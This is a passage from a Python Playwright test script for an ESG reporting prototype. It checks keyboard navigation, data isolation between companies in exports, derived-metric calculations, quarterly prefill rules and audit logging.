p.context.close()

# ---------- 13. N2: rows that open something work from the keyboard ----------
def tab_to(q, sel, limit=260):
    q.evaluate("document.activeElement&&document.activeElement.blur()"); q.keyboard.press('Tab')
    for _ in range(limit):
        if q.evaluate(f"()=>!!document.activeElement&&document.activeElement.matches({json.dumps(sel)})"): return True
        q.keyboard.press('Tab')
    return False
p = mkp()
rowcases = [('part', 'plan', '[data-a=inip]', '.panel'), ('part', 'list', '[data-a=openq]', '.qcard,.qt'), ('gest', 'plans', '[data-a=openplan]', None),
            ('gest', 'camp', '[data-a=opencamp]', None), ('sfira', 'queue', '[data-a=opensub]', '.rhd,.rrow'), ('sfira', 'cat', '[data-a=catp]', '.panel'),
            ('sfira', 'plans', '[data-a=openplan]', None)]
for r_, v, sel, opened in rowcases:
    role(p, r_); nav(p, v); before = p.url + p.locator('h1').inner_text()
    ok = tab_to(p, sel)
    if ok:
        p.keyboard.press('Enter'); p.wait_for_timeout(250)
        ok = (p.locator(opened).count() > 0) if opened else (p.locator('h1').inner_text() != before.replace(p.url, ''))
    check(f'N2 keyboard opens {sel} ({r_}/{v})', ok, '')
    if p.locator('.panel').count(): p.keyboard.press('Escape'); p.wait_for_timeout(150)
role(p, 'gest'); nav(p, 'plans'); click(p, '[data-a=openplan][data-c=c1]'); ok = tab_to(p, '[data-a=inip]')
if ok: p.keyboard.press('Enter'); p.wait_for_timeout(200); ok = p.locator('.panel').count() > 0
check('N2 keyboard opens an initiative (gest/plan)', ok, '')
p.context.close()

# ---------- 14. N3: mobile comment sheet and navigation drawer ----------
p = mkp(390, 844); nav(p, 'list'); click(p, '[data-a=openq][data-v=A26]')
bt = p.locator('.cbtnm').first; bt.focus(); p.keyboard.press('Enter'); p.wait_for_timeout(250)
inn = p.evaluate("()=>!!document.activeElement.closest('.csheet')")
tr = []
for _ in range(10): p.keyboard.press('Tab'); tr.append(p.evaluate("()=>!!document.activeElement.closest('.csheet')"))
p.keyboard.press('Escape'); p.wait_for_timeout(250); back = p.evaluate("()=>document.activeElement.classList.contains('cbtnm')")
check('N3 mobile comment sheet: focus in, trapped, Escape, back to trigger', inn and all(tr) and back and p.locator('.csheet').count() == 0, f'in={inn} trapped={all(tr)} back={back}')
mb = p.locator('.menub'); mb.focus(); p.keyboard.press('Enter'); p.wait_for_timeout(250)
inn = p.evaluate("()=>!!document.activeElement.closest('#side')")
tr = []
for _ in range(8): p.keyboard.press('Tab'); tr.append(p.evaluate("()=>!!document.activeElement.closest('#side')"))
p.keyboard.press('Escape'); p.wait_for_timeout(250); back = p.evaluate("()=>document.activeElement.classList.contains('menub')")
check('N3 mobile navigation drawer: focus in, trapped, Escape, back to trigger', inn and all(tr) and back, f'in={inn} trapped={all(tr)} back={back}')
p.context.close()

# ---------- 15. company isolation in every export of its own dashboards ----------
CLIP = "window.__clip=[];if(navigator.clipboard){navigator.clipboard.writeText=async t=>{window.__clip.push(t)}}"
p = mkp(extra=CLIP); nav(p, 'dash'); files = []; clips = 0
others = ['Logística Atlántica', 'Software de Gestión Ibérica', 'Alimentación Sierra Sur', 'Envases Técnicos Mediterráneo', 'Clínicas Dentales Levante', 'Marta Gil', 'Pablo Méndez', 'Raúl Prieto', 'Sergio Navas']
for tab in ['esg', 'env', 'soc', 'gov']:
    click(p, f'[data-a=dbtab][data-v={tab}]')
    for r in [save(p, '[data-a=dltab]'), save(p, '[data-a=dltabppt]')]: r and files.append(r)
    for card in [x.get_attribute('data-card') for x in p.locator('.dcard').all()]:
        for fm in ['png', 'svg', 'csv', 'xlsx', 'pptx']:
            r = save(p, f'#dc-{card} [data-a=dlm]', f'[data-a=dlx][data-c={card}][data-v={fm}]'); r and files.append(r)
        if p.locator(f'#dc-{card} [data-a=dlm]').count():
            click(p, f'#dc-{card} [data-a=dlm]')
            if p.locator(f'[data-a=cptab][data-c={card}]').count(): click(p, f'[data-a=cptab][data-c={card}]'); p.wait_for_timeout(80); clips += 1
            else: p.keyboard.press('Escape')
nav(p, 'plan'); r = save(p, '[data-a=dlplan][data-f2=xlsx]'); r and files.append(r); r = save(p, '[data-a=dlplan][data-f2=csv]'); r and files.append(r)
texts = [all_text_of(fn, d) for fn, d in files] + p.evaluate('window.__clip')
leaks = sorted({o for t in texts for o in others if o in t})
kinds = sorted({fn.rsplit('.', 1)[1] for fn, _ in files})
check('company isolation in all its exports (png/svg/csv/xlsx/pptx/copy table)', not leaks and {'png', 'svg', 'csv', 'xlsx', 'pptx'} <= set(kinds) and clips >= 20,
      f'{len(files)} files {kinds}, {clips} copied tables; leaks: {leaks}')
p.context.close()

# ================= fase 5 additions =================
A_PTS = ['fin-revenue', 'org-nace-section', 'org-employees-fte', 'org-employees-fte-average',
         'env-ghg-scope1', 'env-ghg-scope2-market', 'env-ghg-scope3', 'env-ghg-total', 'env-ghg-intensity-revenue', 'env-energy-consumption-nonrenewable', 'env-energy-consumption-renewable', 'env-energy-consumption-total', 'env-energy-consumption-nonrenewable-share', 'env-energy-consumption-renewable-share',
         'env-energy-production-nonrenewable', 'env-energy-production-renewable', 'env-energy-production-nonrenewable-share', 'env-waste-hazardous', 'env-waste-radioactive', 'env-waste-hazardous-total', 'env-water-emissions', 'env-fossil-active', 'env-decarb-strategy',
         'soc-pay-hourly-male', 'soc-pay-hourly-female', 'soc-pay-gap-unadjusted', 'soc-fte-change-ma', 'soc-hires-net-total', 'soc-hires-net-organic', 'soc-turnover-fte', 'soc-turnover-rate', 'soc-injuries', 'soc-days-lost-injury', 'soc-survey-regular', 'soc-satisfaction-method',
         'gov-board-female', 'gov-board-male', 'gov-board-female-share', 'gov-csuite-total', 'gov-csuite-female', 'gov-ungc-violations', 'gov-ungc-policy', 'gov-grievance-mechanism', 'gov-cyber-testing']
FNS = {'env-ghg-total', 'env-ghg-intensity-revenue', 'env-energy-consumption-total', 'env-energy-consumption-nonrenewable-share', 'env-energy-consumption-renewable-share', 'env-energy-production-nonrenewable-share',
       'env-waste-hazardous-total', 'soc-pay-gap-unadjusted', 'soc-hires-net-total', 'soc-hires-net-organic', 'soc-turnover-rate', 'gov-board-female-share'}
THM = lambda c: 'env' if c.startswith('env') else 'soc' if c.startswith('soc') else 'gov' if c.startswith('gov') else 'gen'
ORD_IN = [c for th in ['gen', 'env', 'soc', 'gov'] for c in A_PTS if THM(c) == th and c not in FNS]
def esnum(txt):
    m = re.search(r'[-−]?\d[\d.]*(?:,\d+)?', txt.replace(' ', '').replace('\xa0', '')); return float(m.group(0).replace('−', '-').replace('.', '').replace(',', '.')) if m else None
def near_es(txt, exp, tol=None):
    v = esnum(txt); m = re.search(r',(\d+)', txt); d = len(m.group(1)) if m else 0
    return v is not None and abs(v - exp) <= (tol if tol is not None else 0.5 * 10 ** -d + 1e-9)
def thou(x): return f'{round(x):,}'.replace(',', '.')
y1 = Y['c1']['2026']; Q1 = quarters('c1'); QN3 = ['T1 2026', 'T2 2026', 'T3 2026']
h1 = lambda k: sum(Q1[n][k] for n in QN3)
T4c1 = {'env-energy-consumption-renewable': rnd(y1['env-energy-consumption-renewable'] - h1('env-energy-consumption-renewable'), 0), 'org-employees-fte': y1['org-employees-fte'],
        'org-employees-fte-average': 4 * y1['org-employees-fte-average'] - h1('org-employees-fte-average')}
E_SUM = h1('env-energy-consumption-renewable') + T4c1['env-energy-consumption-renewable']
E_LAST = T4c1['org-employees-fte']
E_AVG = (h1('org-employees-fte-average') + T4c1['org-employees-fte-average']) / 4
E_AVG_FTE = (h1('org-employees-fte') + T4c1['org-employees-fte']) / 4
inj3 = [max(0, jsround(y1['soc-injuries'] / 4 + noise('c1' + 'i' + n))) for n in QN3]; inj4 = max(0, y1['soc-injuries'] - sum(inj3))
def txt(q, sel): return q.locator(sel).first.inner_text() if q.locator(sel).count() else ''
def openq(q): nav(q, 'list'); click(q, '[data-a=openq][data-v=A26]')
def goq5(q, code):
    th = THM(code); click(q, f'.secs [data-a=sec][data-v={th}]'); click(q, f'.sqi[data-c="{code}"]')
def typ5(q, code, raw):
    el = q.locator(f'#in-{code}'); el.fill(raw); el.dispatch_event('change'); q.wait_for_timeout(80)
def role5(q, r): click(q, f'.strip [data-a=role][data-v="{r}"]')
def nav5(q, v):
    if q.locator('.menub').is_visible(): click(q, '.menub')
    click(q, f'.nav [data-v="{v}"]')

# ---------- 16. one-by-one sequence: input data only, with the right counts ----------
p = mkp(); openq(p)
seen = []; pos = []
for i in range(len(ORD_IN)):
    seen.append(txt(p, '.qcard .qmeta .cd')); pos.append(txt(p, '.qcard .qch .small')); tot = txt(p, '.qnav .small')
    if i < len(ORD_IN) - 1: click(p, '[data-a=qnext]')
secn = {th: sum(1 for c in ORD_IN if THM(c) == th) for th in ['gen', 'env', 'soc', 'gov']}
posok = all(re.search(rf'de {secn[THM(c)]} ', ps + ' ') for c, ps in zip(seen, pos))
check('F5 one-by-one sequence holds the 32 inputs in order, no derived data', seen == ORD_IN and len(ORD_IN) == 32 and tot.strip() == '32 / 32', f'{len(seen)} cards, last "{tot}", derived seen: {[c for c in seen if c in FNS]}')
check('F5 "Pregunta i de n" counts inputs of the section only', posok, str({k: v for k, v in secn.items()}))
side = p.evaluate("[...document.querySelectorAll('.sqi')].map(e=>e.dataset.c)")
check('F5 side navigation lists no derived data', not (set(side) & FNS) and len(side) > 0, str(side[:4]))
p.context.close()

# ---------- 17. live derived result inside the card of its last source, recomputed here ----------
p = mkp(); openq(p); goq5(p, 'env-ghg-scope3')
t0 = txt(p, '#dli-env-ghg-total')
check('F5 derived shown under its last source, missing component named', 'sin valor: falta Emisiones de GEI de alcance 3' in t0 and '= env-ghg-scope1 + env-ghg-scope2-market + env-ghg-scope3' in t0, t0[:160])
p.locator('#in-env-ghg-scope3').fill('41000'); p.wait_for_timeout(120)       # typing only (input events): the result updates live
tot = y1['env-ghg-scope1'] + y1['env-ghg-scope2-market'] + 41000; rev = rnd(y1['fin-revenue'], -5)
tv = txt(p, '#dlv-env-ghg-total'); iv = txt(p, '#dlv-env-ghg-intensity-revenue')
check('F5 live result while typing · total = scope 1 + 2 + 3', near_es(tv, tot), f'{tv!r} vs {tot}')
check('F5 live result while typing · intensity = total / revenue (M EUR)', near_es(iv, tot / (rev / 1e6)), f'{iv!r} vs {tot / (rev / 1e6):.2f}')
goq5(p, 'gov-board-male'); bt = txt(p, '#dli-gov-board-female-share')
check('F5 board share shown under board (men), recomputed', near_es(bt, 100 * 2 / 7), bt[:80])
check('F5 page errors (live results)', not p.errs, p.errs)
p.context.close()

# ---------- 18. prefill from quarters: sum / last / avg ----------
p = mkp(); openq(p)
pre = {}
for code, exp, how in [('org-employees-fte', E_LAST, 'T4 validado'), ('org-employees-fte-average', E_AVG, 'media de T1–T4 validados'), ('env-energy-consumption-renewable', E_SUM, 'suma de T1–T4 validados')]:
    goq5(p, code); v = p.locator(f'#in-{code}').input_value(); r = txt(p, f'#qref-{code}')
    pre[code] = (v, r[:90])
    check(f'F5 prefill {how.split()[0]} · {code}', near_es(v, exp, 1e-9) and 'Pendiente de confirmar' in r and how in r and p.locator(f'#st-{code} .si-pfp').count() == 1, f'{v!r} vs {exp} · {r[:120]!r}')
pg = txt(p, '#ap-txt'); check('F5 unconfirmed prefills do not count as filled', '8 de 32' in pg, pg)
click(p, '[data-a=submitdlg]'); dt = p.locator('.dlg').inner_text(); dis = p.locator('[data-a=dosubmit]').is_disabled()
check('F5 unconfirmed prefills block submission with their own message', 'Confirme los datos calculados desde trimestres' in dt and all(c in dt for c in pre) and dis, dt[:200])
click(p, '.dlg [data-a=closem]')
role5(p, 'gest'); nav5(p, 'camp'); click(p, 'button[data-a=opencamp][data-v=A26]'); click(p, '[data-a=pcdlg][data-c=c1]'); click(p, '[data-a=dopc]')
nav5(p, 'data'); click(p, '[data-a=gdfund][data-v=F1]')
cells = {c: txt(p, f'[data-a=cell][data-c=c1][data-v="{c}"]') for c in pre}
revc = txt(p, '[data-a=cell][data-c=c1][data-v="fin-revenue"]')
check('F5 unconfirmed prefills stay out of a partial close', all(not re.search(r'\d', v) for v in cells.values()) and '87,3' in revc, f'{cells} rev {revc!r}')
role5(p, 'part'); openq(p); click(p, '[data-a=submitdlg]'); click(p, '[data-a=pfall]')
dt = p.locator('.dlg').inner_text(); click(p, '.dlg [data-a=closem]'); pg = txt(p, '#ap-txt')
check('F5 "Confirmar todos los calculados" confirms and counts them (8 typed + 4 prefills, incl. the yes/no "any" one)', 'Confirme los datos' not in dt and '12 de 32' in pg, pg)
goq5(p, 'org-employees-fte')
typ5(p, 'org-employees-fte', '430'); c430 = txt(p, '#coh-org-employees-fte'); o430 = txt(p, '#or-org-employees-fte')
typ5(p, 'org-employees-fte', '420'); c420 = txt(p, '#coh-org-employees-fte')
check('F5 corrected prefill > 1 % asks for a comment, does not block', 'difiere' in c430 and 'no impide el envío' in c430 and 'corregido' in o430 and c420 == '', f'{c430[:90]!r} {o430!r} {c420!r}')
typ5(p, 'org-employees-fte', '430')
click(p, '[data-a=submitdlg]'); dt = p.locator('.dlg').inner_text(); click(p, '.dlg [data-a=closem]')
check('F5 coherence warning listed as non-blocking in the summary', 'no impiden el envío' in dt and 'org-employees-fte' in dt.split('no impiden el envío')[1][:400], '')
role5(p, 'sfira'); nav5(p, 'queue'); click(p, '[data-a=sq][data-v=Borrador]'); click(p, 'button[data-a=opensub][data-c=c1]')
click(p, '[data-a=rexp][data-c=org-employees-fte]'); click(p, '[data-a=rexp][data-c=env-energy-consumption-renewable]')
rv = p.locator('.card.qt').inner_text()
check('F5 origin visible to Sfira in review (corrected / confirmed)', 'Calculado desde trimestres y corregido' in rv and 'Calculado desde trimestres y confirmado' in rv, '')
nav5(p, 'log'); lg = p.locator('.tw').inner_text()
check('F5 origin in the audit log', 'Calculado desde trimestres corregido' in lg and 'Calculado desde trimestres confirmado' in lg, '')
role5(p, 'gest'); nav5(p, 'camp'); click(p, 'button[data-a=opencamp][data-v=A26]'); click(p, '[data-a=pcdlg][data-c=c1]'); click(p, '[data-a=dopc]')
nav5(p, 'data'); click(p, '[data-a=gdfund][data-v=F1]'); click(p, '[data-a=cell][data-c=c1][data-v="org-employees-fte"]'); pt = txt(p, '.panel'); click(p, '[data-a=pclose]')
check('F5 origin in the data grid detail', 'Calculado desde trimestres y corregido' in pt and '430' in pt, pt[:160])
check('F5 page errors (prefill)', not p.errs, p.errs)
p.context.close()

# ---------- 19. closing rules: three levels, no Q4, screen changes drive the questionnaire and the log ----------
p = mkp(); openq(p); goq5(p, 'soc-injuries')
r = txt(p, '#qref-soc-injuries'); v = p.locator('#in-soc-injuries').input_value()
check('F5 exception "report": no prefill, informative reference only', v == '' and 'se informa de nuevo' in r and 'excepción para esta participada' in r and f'acumulado T1–T4 = {int(sum(inj3) + inj4)}' in r, f'{v!r} {r[:160]!r}')
# T1 (fase 7): the edge is the SPECIFICATION's: cumulative of ALL validated quarters (T1–T4 here), computed by hand
CUM4 = int(sum(inj3) + inj4)
typ5(p, 'soc-injuries', str(CUM4)); a = txt(p, '#coh-soc-injuries')
typ5(p, 'soc-injuries', str(CUM4 - 1)); b_ = txt(p, '#coh-soc-injuries')
check('F5/T1 plausibility edge (flow): equal to the T1–T4 cumulative no warning, one less warns', a == '' and f'menor que el acumulado de T1–T4 ({CUM4})' in b_ and 'no impide el envío' in b_, f'{a!r} | {b_[:120]!r}')
role5(p, 'sfira'); nav5(p, 'cat'); click(p, '[data-a=cattab][data-v=rules]'); p.screenshot(path=ALT + 'prototipo/shots/d-102-closing-rules.png')
p.select_option('[data-f=rinst][data-c=org-employees-fte]', 'avg'); p.wait_for_timeout(120)
role5(p, 'part'); openq(p); goq5(p, 'org-employees-fte'); v = p.locator('#in-org-employees-fte').input_value(); r = txt(p, '#qref-org-employees-fte')
check('F5 manager rule (avg) overrides the catalogue (last)', near_es(v, E_AVG_FTE, 1e-9) and 'regla de la gestora' in r and 'media de T1–T4' in r, f'{v!r} vs {E_AVG_FTE} {r[:120]!r}')
role5(p, 'sfira'); nav5(p, 'cat')
p.select_option('[data-f=rxc]', 'org-employees-fte'); p.select_option('[data-f=rxco]', 'c1'); p.select_option('[data-f=rxr]', 'report'); click(p, '[data-a=rexcadd]')
role5(p, 'part'); openq(p); goq5(p, 'org-employees-fte'); v = p.locator('#in-org-employees-fte').input_value(); r = txt(p, '#qref-org-employees-fte')
check('F5 company exception (report) overrides the manager rule; report never prefills', v == '' and 'excepción para esta participada' in r and 'Pendiente' not in r, f'{v!r} {r[:120]!r}')
role5(p, 'sfira'); nav5(p, 'cat'); click(p, '[data-a=rq4][data-v="0"]')
role5(p, 'part'); openq(p); goq5(p, 'env-energy-consumption-renewable'); v = p.locator('#in-env-energy-consumption-renewable').input_value(); r = txt(p, '#qref-env-energy-consumption-renewable')
goq5(p, 'org-employees-fte-average'); v2 = p.locator('#in-org-employees-fte-average').input_value()
check('F5 instance without Q4: effective rule "report" for every data point', v == '' and v2 == '' and 'la instancia no pide T4' in r, f'{v!r} {v2!r} {r[:120]!r}')
role5(p, 'sfira'); nav5(p, 'log'); n = sum(1 for x in p.locator('.tw tbody tr').all_inner_texts() if 'Regla de cierre anual cambiada' in x)
check('F5 every rule change is in the audit log', n >= 4, f'{n} entries (3 changes + 1 seeded)')
check('F5 page errors (rules)', not p.errs, p.errs)
p.context.close()

# ---------- 20. direct entry of a derived data point: the four precedence cases ----------
calc = lambda s3: y1['env-ghg-scope1'] + y1['env-ghg-scope2-market'] + s3
p = mkp(); openq(p); goq5(p, 'env-ghg-scope3')
click(p, '[data-a=diron][data-c=env-ghg-total]'); typ5(p, 'env-ghg-total', '50000')
tv = txt(p, '#dlv-env-ghg-total'); iv = txt(p, '#dlv-env-ghg-intensity-revenue'); dl = txt(p, '#dli-env-ghg-total')
check('F5 precedence · direct entry with missing sources counts', near_es(tv, 50000) and 'Entrada directa' in dl and near_es(iv, 50000 / (rnd(y1['fin-revenue'], -5) / 1e6)), f'{tv!r} {iv!r}')
p.screenshot(path=ALT + 'prototipo/shots/d-100-direct-entry.png')
click(p, '[data-a=submitdlg]'); h = p.locator('.dlg').inner_html(); click(p, '.dlg [data-a=closem]')
seg = h.split('Faltan datos por completar')[1].split('<h3')[0] if 'Faltan datos por completar' in h else ''
blocked_before = 'env-ghg-scope3' in seg
click(p, '[data-a=dirna][data-c=env-ghg-total]')
click(p, '[data-a=submitdlg]'); h = p.locator('.dlg').inner_html(); click(p, '.dlg [data-a=closem]')
seg = h.split('Faltan datos por completar')[1].split('<h3')[0] if 'Faltan datos por completar' in h else ''
nas = h.split('Marcados como no disponibles')[1] if 'Marcados como no disponibles' in h else ''
check('F5 missing sources block until marked "no disponible" in one step', blocked_before and 'env-ghg-scope3' not in seg and 'env-ghg-scope3' in nas and p.locator('#in-env-ghg-scope3').is_disabled(), '')
p.context.close()
p = mkp(); openq(p); goq5(p, 'env-ghg-scope3'); typ5(p, 'env-ghg-scope3', '41000'); C = calc(41000)
click(p, '[data-a=diron][data-c=env-ghg-total]'); typ5(p, 'env-ghg-total', es(C * 1.05)); ch = txt(p, '#coh-env-ghg-total'); tv = txt(p, '#dlv-env-ghg-total')
check('F5 precedence · direct entry + all sources > 1 %: direct counts, warning shows both figures', near_es(tv, C * 1.05) and 'difiere' in ch and thou(C) in ch and thou(C * 1.05) in ch and 'no impide' in ch, f'{tv!r} {ch[:160]!r}')
p.screenshot(path=ALT + 'prototipo/shots/d-101-direct-coherence.png')
typ5(p, 'env-ghg-total', es(C * 1.005)); ch2 = txt(p, '#coh-env-ghg-total')
click(p, '[data-a=diroff][data-c=env-ghg-total]'); tv = txt(p, '#dlv-env-ghg-total')
check('F5 precedence · within 1 % no warning; removing the direct entry goes back to the calculation', ch2 == '' and near_es(tv, C) and p.locator('#in-env-ghg-total').count() == 0, f'{ch2!r} {tv!r}')
check('F5 page errors (direct entry)', not p.errs, p.errs)
p.context.close()

# ---------- 21. direct total in dashboards: total uses it, breakdown never invented, coverage ----------
y2 = Y['c2']['2026']; C2TOT = rnd(y2['env-ghg-scope1'] * 1.38 + y2['env-ghg-scope2-market'] + y2['env-ghg-scope3'], -2)
p = mkp(); role(p, 'sfira'); nav(p, 'queue'); click(p, 'button[data-a=opensub][data-c=c2]')
click(p, '[data-a=rexp][data-c=env-ghg-total]'); rv = p.locator('[data-rrow="env-ghg-total"] + .qdet').inner_text()
check('F5 direct entry visible to Sfira, accept/return available', 'Introducido directamente, sin desglose' in rv and p.locator('[data-a=dec][data-c=env-ghg-total]').count() == 2, rv[:120])
click(p, '[data-a=valdlg]'); click(p, '[data-a=doval]')
role(p, 'gest'); nav(p, 'dash'); click(p, '[data-a=dbtab][data-v=esg]')
t1 = table_val('esg-ghg', '2026'); check('F5 total uses the direct entry (c2 + c3 + c4)', near(t1, EXP['ghg 2026 c3+c4'] + C2TOT), f'{t1} vs {EXP["ghg 2026 c3+c4"] + C2TOT}')
click(p, '[data-a=dbtab][data-v=env]')
fn, cb = save(p, '#dc-env-ghgsc [data-a=dlm]', '[data-a=dlx][data-c=env-ghgsc][data-v=csv]')
rows = list(csv.reader(io.StringIO(cb.decode('utf-8-sig')), delimiter=';')); hdr = rows[0]; r26 = next(r for r in rows if r[0] == '2026')
c2cols = [i for i, h_ in enumerate(hdr) if 'Logística Atlántica' in h_]; covi = next((i for i, h_ in enumerate(hdr) if h_.startswith('Cobertura')), None)
sc = [float(r26[i].replace(',', '.')) for i, h_ in enumerate(hdr) if re.match(r'(Alcance|Scope)', h_) and r26[i]]
check('F5 scope breakdown never invented for the direct total (chart export)', all(r26[i] == '' for i in c2cols) and (covi is None or r26[covi] == '2 de 6') and abs(sum(sc) - EXP['ghg 2026 c3+c4']) <= 1.5 if sc else all(r26[i] == '' for i in c2cols), f'{dict(zip(hdr, r26))}')
click(p, '[data-a=dbtab][data-v=esg]')
fn, cb = save(p, '#dc-esg-ghg [data-a=dlm]', '[data-a=dlx][data-c=esg-ghg][data-v=csv]')
rows = list(csv.reader(io.StringIO(cb.decode('utf-8-sig')), delimiter=';')); hdr = rows[0]; r26 = next(r for r in rows if r[0] == '2026')
covi = next(i for i, h_ in enumerate(hdr) if h_.startswith('Cobertura'))
check('F5 coverage n/N: total 3 of 6 with the direct entry', r26[covi] == '3 de 6', r26[covi])
nav(p, 'data'); click(p, '[data-a=gdfund][data-v=F1]'); c23 = txt(p, '[data-a=cell][data-c=c2][data-v="env-ghg-scope3"]')
check('F5 grid: no scope 3 value for the company that reported only the total', not re.search(r'\d', c23), repr(c23))
check('F5 page errors (dashboards with direct total)', not p.errs, p.errs)
p.context.close()

# ---------- 22. leak sweep with a sentinel typed as a direct entry ----------
p = mkp(); openq(p); goq5(p, 'env-ghg-scope3'); click(p, '[data-a=diron][data-c=env-ghg-total]'); typ5(p, 'env-ghg-total', '777777')
goq5(p, 'env-energy-consumption-renewable'); click(p, '[data-a=diron][data-c=env-energy-consumption-total]'); typ5(p, 'env-energy-consumption-total', '777777')
SENT = re.compile(r'777[.,   ]?777'); hits = []
role(p, 'gest')
def scan5(where):
    if SENT.search(p.locator('body').inner_text()) or SENT.search(p.content()): hits.append(where)
for v in ['home', 'port', 'camp', 'data', 'dash', 'plans', 'exp']: nav(p, v); scan5(v)
nav(p, 'data')
for f in ['F1', 'F2']:
    click(p, f'[data-a=gdfund][data-v={f}]'); scan5('data ' + f)
    for cell in p.locator('[data-a=cell][data-c=c1]').all(): cell.click(); p.wait_for_timeout(30); scan5('cell'); click(p, '[data-a=pclose]')
nav(p, 'dash'); ex = []
for tab in ['esg', 'env', 'soc', 'gov']:
    click(p, f'[data-a=dbtab][data-v={tab}]')
    for d in p.locator('[data-a=dbdata]').all(): d.click(); p.wait_for_timeout(20)
    scan5('dash ' + tab); r = save(p, '[data-a=dltab]'); r and ex.append(r)
nav(p, 'exp')
for f in ['F1', 'F2']:
    click(p, f'[data-a=gdfund][data-v={f}]')
    for fm in ['xlsx', 'csv']: r = save(p, f'[data-a=download][data-f2={fm}]'); r and ex.append(r)
for fn, data in ex:
    if SENT.search(all_text_of(fn, data)): hits.append('export ' + fn)
check('F5 leak sweep · direct entry sentinel never reaches the manager', not hits and len(ex) >= 8, f'{len(ex)} exports; hits {hits[:6]}')
p.context.close()

# ---------- 23. the two new derived data points, recomputed here (Sfira review of c5 and c3) ----------
def prod(cid, i):
    ren = rnd(2350 * 1.04 ** (i - 2) * (1 + .03 * noise(cid + 'prr' + str(i))), 0) if cid == 'c5' else 0
    nr = rnd(5200 * .98 ** (i - 2) * (1 + .03 * noise(cid + 'prn' + str(i))), 0) if cid == 'c5' else 0
    return nr, ren
nr26, rn26 = prod('c5', 3); nr25, rn25 = prod('c5', 2)
p = mkp(); role(p, 'sfira'); nav(p, 'queue'); click(p, '[data-a=sq][data-v=all]'); click(p, 'button[data-a=opensub][data-c=c5]')
sv = txt(p, '[data-rrow="env-energy-production-nonrenewable-share"] .rv'); sp = txt(p, '[data-rrow="env-energy-production-nonrenewable-share"] .rp')
check('F5 new derived · non-renewable production share (c5 2026 and 2025)', near_es(sv, 100 * nr26 / (nr26 + rn26)) and near_es(sp.split(':')[-1], 100 * nr25 / (nr25 + rn25)), f'{sv!r} {sp!r} want {100 * nr26 / (nr26 + rn26):.2f} / {100 * nr25 / (nr25 + rn25):.2f}')
wv = txt(p, '[data-rrow="env-waste-hazardous-total"] .rv')
check('F5 new derived · hazardous + radioactive waste (c5, radioactive 0)', near_es(wv, Y['c5']['2026']['env-waste-hazardous'] + 0), f'{wv!r} vs {Y["c5"]["2026"]["env-waste-hazardous"]}')
nav(p, 'queue'); click(p, '[data-a=sq][data-v=all]'); click(p, 'button[data-a=opensub][data-c=c3]')
wv = txt(p, '[data-rrow="env-waste-hazardous-total"] .rv'); check('F5 new derived · hazardous + radioactive waste (c3)', near_es(wv, 12400), wv)
check('F5 page errors (new derived)', not p.errs, p.errs)
p.context.close()

# ================= fase 6 additions =================
# ---------- 24. which derived data accept a direct entry (card and list), and the catalogue attribute ----------
DIR_YES = {'env-ghg-total', 'env-energy-consumption-total', 'env-waste-hazardous-total', 'soc-pay-gap-unadjusted', 'gov-board-female-share', 'env-energy-consumption-nonrenewable-share',
           'env-energy-consumption-renewable-share', 'env-energy-production-nonrenewable-share', 'soc-turnover-rate', 'gov-board-total'}
DIR_NO = {'env-ghg-intensity-revenue', 'env-energy-intensity-revenue', 'soc-hires-net-total', 'soc-hires-net-organic'}
HOSTS = {'env-ghg-scope3': ['env-ghg-total', 'env-ghg-intensity-revenue'], 'env-energy-consumption-renewable': ['env-energy-consumption-total', 'env-energy-consumption-nonrenewable-share', 'env-energy-consumption-renewable-share'],
         'env-energy-production-renewable': ['env-energy-production-nonrenewable-share'], 'env-waste-radioactive': ['env-waste-hazardous-total'], 'soc-pay-hourly-female': ['soc-pay-gap-unadjusted'],
         'org-employees-fte': ['soc-hires-net-total'], 'soc-fte-change-ma': ['soc-hires-net-organic'], 'soc-turnover-fte': ['soc-turnover-rate'], 'gov-board-male': ['gov-board-female-share']}
p = mkp(); openq(p); bad = []
for host, ds in HOSTS.items():
    goq5(p, host)
    for d in ds:
        has = p.locator(f'.qcard [data-a=diron][data-c="{d}"]').count() > 0; shown = p.locator(f'#dli-{d}').count() > 0
        if not shown or has != (d in DIR_YES): bad.append(('card', d, shown, has))
click(p, '[data-a=qview][data-v=list]')
for th in ['env', 'soc', 'gov']:
    click(p, f'.secs [data-a=sec][data-v={th}]')
    for d in [x for x in (DIR_YES | DIR_NO) if THM(x) == th and x in A_PTS]:
        click(p, f'[data-a=qexp][data-c="{d}"]'); has = p.locator(f'#det-{d} [data-a=diron]').count() > 0
        if has != (d in DIR_YES): bad.append(('list', d, has))
        click(p, f'[data-a=qexp][data-c="{d}"]')
check('F6 direct entry offered only where the catalogue allows it (card and list)', not bad, str(bad))
role5(p, 'sfira'); nav5(p, 'cat'); attr = {}
for d in ['env-ghg-intensity-revenue', 'env-energy-intensity-revenue', 'soc-hires-net-total', 'gov-board-total', 'env-ghg-total', 'soc-turnover-rate']:
    p.fill('#catQ', d); p.wait_for_timeout(120); click(p, f'button[data-a=catp][data-c="{d}"]'); t_ = txt(p, '.panel')
    m = re.search(r'Admite entrada directa\s*\n?\s*(Sí|No)', t_); attr[d] = m.group(1) if m else None; p.keyboard.press('Escape'); p.wait_for_timeout(120)
check('F6 catalogue detail shows the direct-entry attribute (read only)', all(attr[d] == ('Sí' if d in DIR_YES else 'No') for d in attr), str(attr))
check('F6 page errors (direct-entry attribute)', not p.errs, p.errs)
p.context.close()

# ---------- 25. "Origen del valor" in the data export, one case of each type, no leaks ----------
p = mkp(); role(p, 'sfira'); nav(p, 'queue'); click(p, 'button[data-a=opensub][data-c=c2]'); click(p, '[data-a=valdlg]'); click(p, '[data-a=doval]')
role(p, 'gest'); nav(p, 'exp'); click(p, '[data-a=gdfund][data-v=F1]')
fn, xb = save(p, '[data-a=download][data-f2=xlsx]')
import openpyxl
ws = openpyxl.load_workbook(io.BytesIO(xb)).worksheets[0]; rws = list(ws.iter_rows(values_only=True)); hd = list(rws[0])
io_, it_, ic_, ico = hd.index('Origen del valor') if 'Origen del valor' in hd else None, hd.index('Tipo de dato') if 'Tipo de dato' in hd else None, hd.index('Código'), hd.index('Participada')
got = {(r[ico], r[ic_]): (r[it_], r[io_]) for r in rws[1:]} if io_ is not None and it_ is not None else {}
want = {('Clínicas Dentales Levante', 'env-ghg-scope1'): ('Introducido', 'Introducido'), ('Clínicas Dentales Levante', 'env-ghg-total'): ('Derivado', 'Calculado por fórmula'),
        ('Clínicas Dentales Levante', 'fin-revenue'): ('Introducido', 'Calculado desde trimestres y confirmado'),
        ('Clínicas Dentales Levante', 'env-energy-consumption-renewable'): ('Introducido', 'Calculado desde trimestres y corregido'),
